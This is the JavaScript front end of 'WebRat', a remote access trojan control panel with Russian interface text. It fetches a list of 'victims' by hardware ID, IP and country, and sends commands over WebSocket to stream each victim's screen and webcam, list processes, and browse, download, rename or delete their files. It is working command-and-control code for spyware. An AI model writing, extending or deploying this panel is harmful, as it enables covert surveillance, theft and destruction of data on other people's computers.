(() => {
  const container = document.getElementById('tableContainer');
  const menuMain = document.getElementById('menuMain');
  const menuClient = document.getElementById('menuClient');

  let currentTab = 'webrat';
  let currentClientHwid = null;
  let filter = 'all';
  let victimsPollTimer = null;
  let ws = null;
  let activeStream = null; // 'remote' | 'webcam'

  // ---- WebSocket к серверу ----
  function connectWS() {
    const proto = location.protocol === 'https:' ? 'wss://' : 'ws://';
    ws = new WebSocket(proto + location.host);
    ws.onopen = () => { if (currentClientHwid) ws.send(JSON.stringify({ type: 'watch', hwid: currentClientHwid })); };
    ws.onmessage = (ev) => {
      let msg; try { msg = JSON.parse(ev.data); } catch { return; }
      if (msg.type === 'frame') {
        if (msg.stream === 'remote' && activeStream === 'remote') {
          const img = document.getElementById('remoteImg');
          if (img) img.src = 'data:image/jpeg;base64,' + msg.data;
        } else if (msg.stream === 'webcam' && activeStream === 'webcam') {
          const img = document.getElementById('webcamImg');
          if (img) img.src = 'data:image/jpeg;base64,' + msg.data;
        }
      } else if (msg.type === 'result') {
        handleResult(msg);
      }
    };
    ws.onclose = () => setTimeout(connectWS, 2000);
  }
  connectWS();

  function sendWS(obj) { if (ws && ws.readyState === 1) ws.send(JSON.stringify(obj)); }

  // ---- Меню ----
  document.querySelectorAll('#menuMain .lefe-item-wrapper, .bottom-account-wrapper').forEach(item => {
    item.addEventListener('click', () => {
      const tab = item.dataset.tab; if (!tab) return;
      setActiveMain(item); switchTab(tab);
    });
  });
  menuClient.querySelectorAll('.lefe-item-wrapper').forEach(item => {
    item.addEventListener('click', () => {
      const action = item.dataset.clientAction;
      menuClient.querySelectorAll('.lefe-item-wrapper').forEach(x => x.classList.remove('active'));
      item.classList.add('active');
      if (action === 'back') backToMain(); else renderClientSection(action);
    });
  });

  function setActiveMain(el) {
    document.querySelectorAll('#menuMain .lefe-item-wrapper, .bottom-account-wrapper').forEach(x => x.classList.remove('active'));
    el.classList.add('active');
  }

  function switchTab(tab) {
    currentTab = tab; currentClientHwid = null; stopVictimsPoll();
    if (ws && ws.readyState === 1) sendWS({ type: 'unwatch' });
    activeStream = null;
    if (tab === 'webrat') renderWebRatPage();
    else if (tab === 'userlist') { renderUserList(); startVictimsPoll(); }
    else renderPlaceholder(tab);
  }

  function renderWebRatPage() {
    container.innerHTML = `
      <div class="page-placeholder">
        <h1>WebRat</h1>
        <div class="author">Сделал: <b>dodo_paca</b></div>
        <div style="max-width:600px;text-align:center;margin-top:20px;line-height:1.6;color:#bbb;">
          WebRat — панель управления для удалённого мониторинга и администрирования.
        </div>
      </div>`;
  }
  function renderPlaceholder(name) {
    container.innerHTML = `<div class="page-placeholder"><h1>${name}</h1><div>В разработке…</div></div>`;
  }

  // ---- User list ----
  function startVictimsPoll() { stopVictimsPoll(); fetchVictims(); victimsPollTimer = setInterval(fetchVictims, 3000); }
  function stopVictimsPoll() { if (victimsPollTimer) { clearInterval(victimsPollTimer); victimsPollTimer = null; } }

  function renderUserList() {
    container.innerHTML = `
      <div class="filter-bar">
        <button class="filter-btn active" data-filter="all">All</button>
        <button class="filter-btn" data-filter="online">Online</button>
        <button class="filter-btn" data-filter="offline">Offline</button>
      </div>
      <div id="tableWrap"></div>`;
    document.querySelectorAll('.filter-btn').forEach(btn => {
      btn.addEventListener('click', () => {
        filter = btn.dataset.filter;
        document.querySelectorAll('.filter-btn').forEach(b => b.classList.remove('active'));
        btn.classList.add('active');
        fetchVictims();
      });
    });
    fetchVictims();
  }

  async function fetchVictims() {
    if (currentTab !== 'userlist') return;
    let data = [];
    try { const r = await fetch('/api/victims'); data = await r.json(); } catch {}
    const filtered = data.filter(v => filter === 'all' ? true : (v.status || 'online') === filter);
    const wrap = document.getElementById('tableWrap'); if (!wrap) return;
    const rows = filtered.map(v => {
      const st = (v.status || 'online') === 'online' ? 'online' : 'offline';
      const flag = v.countryCode ? `<img class="flag" src="https://flagcdn.com/24x18/${v.countryCode}.png">` : '';
      return `<tr class="user-row" data-hwid="${v.hwid}">
        <td><span class="pc-status ${st}"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="2" y="3" width="20" height="14" rx="2"/><path d="M8 21h8M12 17v4"/></svg></span></td>
        <td>${v.hwid || 'N/A'}</td><td>${v.pcName}</td><td>${v.ip}</td>
        <td>${flag}${v.country || 'N/A'}</td><td>${v.os}</td><td>Just now</td></tr>`;
    }).join('');
    wrap.innerHTML = `<table class="user-list-table"><thead><tr><th></th><th>HWID</th><th>PC Name</th><th>IP</th><th>Country</th><th>OS</th><th>Last Online</th></tr></thead><tbody>${rows || `<tr><td colspan="7" style="text-align:center;color:#888;">Нет клиентов</td></tr>`}</tbody></table>`;
    wrap.querySelectorAll('.user-row').forEach(tr => tr.addEventListener('click', () => openClientMenu(tr.dataset.hwid)));
  }

  // ---- Меню клиента ----
  function openClientMenu(hwid) {
    currentClientHwid = hwid; stopVictimsPoll();
    menuMain.style.display = 'none'; menuClient.style.display = 'flex';
    menuClient.style.flexDirection = 'column'; menuClient.style.gap = '5px';
    menuClient.querySelectorAll('.lefe-item-wrapper').forEach(x => x.classList.remove('active'));
    menuClient.querySelector('[data-client-action="back"]').classList.add('active');
    sendWS({ type: 'watch', hwid });
    container.innerHTML = `<div class="page-placeholder"><h1>${hwid}</h1><div>Выберите действие слева</div></div>`;
  }
  function backToMain() {
    sendWS({ type: 'unwatch' });
    currentClientHwid = null; activeStream = null;
    menuClient.style.display = 'none'; menuMain.style.display = 'flex';
    menuMain.style.flexDirection = 'column'; menuMain.style.gap = '5px';
    switchTab('userlist');
  }

  // ---- Разделы клиента ----
  let processesTimer = null;
  function renderClientSection(action) {
    if (processesTimer) { clearInterval(processesTimer); processesTimer = null; }
    activeStream = null;

    if (action === 'remote') {
      container.innerHTML = `
        <div class="command-panel">
          <h2>Remote desktop</h2>
          <div class="subtitle">Клиент: ${currentClientHwid}</div>
          <div class="stream-controls">
            <button id="remoteToggle" class="toggle-btn">OFF</button>
          </div>
          <div class="stream-wrap"><img id="remoteImg" alt=""></div>
        </div>`;
      const btn = document.getElementById('remoteToggle');
      btn.addEventListener('click', () => {
        if (activeStream === 'remote') {
          activeStream = null; btn.textContent = 'OFF'; btn.classList.remove('on');
          sendWS({ type: 'command', id: 'stop', hwid: currentClientHwid, cmd: 'stream_stop', payload: 'remote' });
        } else {
          activeStream = 'remote'; btn.textContent = 'ON'; btn.classList.add('on');
          sendWS({ type: 'command', id: 'start', hwid: currentClientHwid, cmd: 'stream_start', payload: 'remote' });
        }
      });
    } else if (action === 'webcam') {
      container.innerHTML = `
        <div class="command-panel">
          <h2>Webcam</h2>
          <div class="subtitle">Клиент: ${currentClientHwid}</div>
          <div class="stream-controls">
            <button id="webcamToggle" class="toggle-btn">OFF</button>
          </div>
          <div class="stream-wrap"><img id="webcamImg" alt=""></div>
        </div>`;
      const btn = document.getElementById('webcamToggle');
      btn.addEventListener('click', () => {
        if (activeStream === 'webcam') {
          activeStream = null; btn.textContent = 'OFF'; btn.classList.remove('on');
          sendWS({ type: 'command', id: 'stop', hwid: currentClientHwid, cmd: 'stream_stop', payload: 'webcam' });
        } else {
          activeStream = 'webcam'; btn.textContent = 'ON'; btn.classList.add('on');
          sendWS({ type: 'command', id: 'start', hwid: currentClientHwid, cmd: 'stream_start', payload: 'webcam' });
        }
      });
    } else if (action === 'processes') {
      container.innerHTML = `
        <div class="command-panel">
          <h2>Processes</h2>
          <div class="subtitle">Клиент: ${currentClientHwid} — обновляется автоматически</div>
          <div class="result-box" id="procResult">Загрузка…</div>
        </div>`;
      const refresh = () => sendWS({ type: 'command', id: 'proc-' + Date.now(), hwid: currentClientHwid, cmd: 'processes', payload: '' });
      refresh();
      processesTimer = setInterval(refresh, 2000);
    } else if (action === 'files') {
      container.innerHTML = `
        <div class="command-panel">
          <h2>File manager</h2>
          <div class="subtitle">Клиент: ${currentClientHwid}</div>
          <div class="fm-toolbar">
            <input id="fmPath" class="fm-path" value="C:\\">
            <button id="fmGo" class="fm-btn">Перейти</button>
          </div>
          <div id="fmList" class="fm-list"></div>
        </div>`;
      const input = document.getElementById('fmPath');
      const go = () => listDir(input.value);
      document.getElementById('fmGo').addEventListener('click', go);
      input.addEventListener('keydown', (e) => { if (e.key === 'Enter') go(); });
      listDir('C:\\');
    }
  }

  function listDir(path) {
    sendWS({ type: 'command', id: 'fm-' + Date.now(), hwid: currentClientHwid, cmd: 'files_list', payload: path });
  }

  // ---- Обработка результатов ----
  function handleResult(msg) {
    if (msg.cmd === 'processes') {
      const box = document.getElementById('procResult'); if (!box) return;
      let procs = [];
      try { procs = JSON.parse(msg.data); } catch {}
      if (!Array.isArray(procs)) return;
      const rows = procs.map(p => `<tr><td>${p.name}</td><td>${p.pid}</td></tr>`).join('');
      box.innerHTML = `<table class="proc-table"><thead><tr><th>Process</th><th>PID</th></tr></thead><tbody>${rows}</tbody></table>`;
    } else if (msg.cmd === 'files_list') {
      const box = document.getElementById('fmList'); if (!box) return;
      let items = [];
      try { items = JSON.parse(msg.data); } catch {}
      if (!Array.isArray(items)) return;
      box.innerHTML = items.map(it => `
        <div class="fm-item" data-name="${it.name}" data-dir="${it.isDir ? '1' : '0'}">
          <span class="icon">${it.isDir ? '📁' : '📄'}</span>
          <span class="name">${it.name}</span>
          <span class="size">${it.isDir ? '' : formatSize(it.size)}</span>
        </div>`).join('');

      box.querySelectorAll('.fm-item').forEach(el => {
        el.addEventListener('dblclick', () => {
          const name = el.dataset.name;
          const isDir = el.dataset.dir === '1';
          if (!isDir) return;
          const cur = document.getElementById('fmPath').value;
          const next = cur.endsWith('\\') ? cur + name : cur + '\\' + name;
          document.getElementById('fmPath').value = next;
          listDir(next);
        });
        el.addEventListener('contextmenu', (e) => {
          e.preventDefault();
          openFmContext(e.clientX, e.clientY, el.dataset.name, el.dataset.dir === '1');
        });
      });
    }
  }

  function formatSize(s) {
    if (s == null) return '';
    if (s < 1024) return s + ' B';
    if (s < 1024*1024) return (s/1024).toFixed(1) + ' KB';
    if (s < 1024*1024*1024) return (s/1024/1024).toFixed(1) + ' MB';
    return (s/1024/1024/1024).toFixed(1) + ' GB';
  }

  // ---- Контекстное меню File Manager ----
  let fmCtx = null;
  function openFmContext(x, y, name, isDir) {
    closeFmContext();
    const cur = document.getElementById('fmPath').value;
    const full = cur.endsWith('\\') ? cur + name : cur + '\\' + name;
    fmCtx = document.createElement('div');
    fmCtx.className = 'fm-context';
    fmCtx.style.left = x + 'px'; fmCtx.style.top = y + 'px';
    fmCtx.innerHTML = `
      <div data-act="download">Скачать</div>
      <div data-act="rename">Переименовать</div>
      <div data-act="delete">Удалить</div>`;
    document.body.appendChild(fmCtx);
    fmCtx.querySelectorAll('div').forEach(d => d.addEventListener('click', () => {
      const act = d.dataset.act;
      if (act === 'delete') {
        if (confirm('Удалить ' + name + '?')) {
          sendWS({ type: 'command', id: 'fm-' + Date.now(), hwid: currentClientHwid, cmd: 'files_delete', payload: full });
        }
      } else if (act === 'rename') {
        const newName = prompt('Новое имя:', name);
        if (newName) sendWS({ type: 'command', id: 'fm-' + Date.now(), hwid: currentClientHwid, cmd: 'files_rename', payload: JSON.stringify({ from: full, to: cur + '\\' + newName }) });
      } else if (act === 'download') {
        sendWS({ type: 'command', id: 'fm-' + Date.now(), hwid: currentClientHwid, cmd: 'files_download', payload: full });
      }
      closeFmContext();
    }));
    setTimeout(() => document.addEventListener('click', closeFmContext, { once: true }), 50);
  }
  function closeFmContext() { if (fmCtx) { fmCtx.remove(); fmCtx = null; } }

  switchTab('webrat');
})();
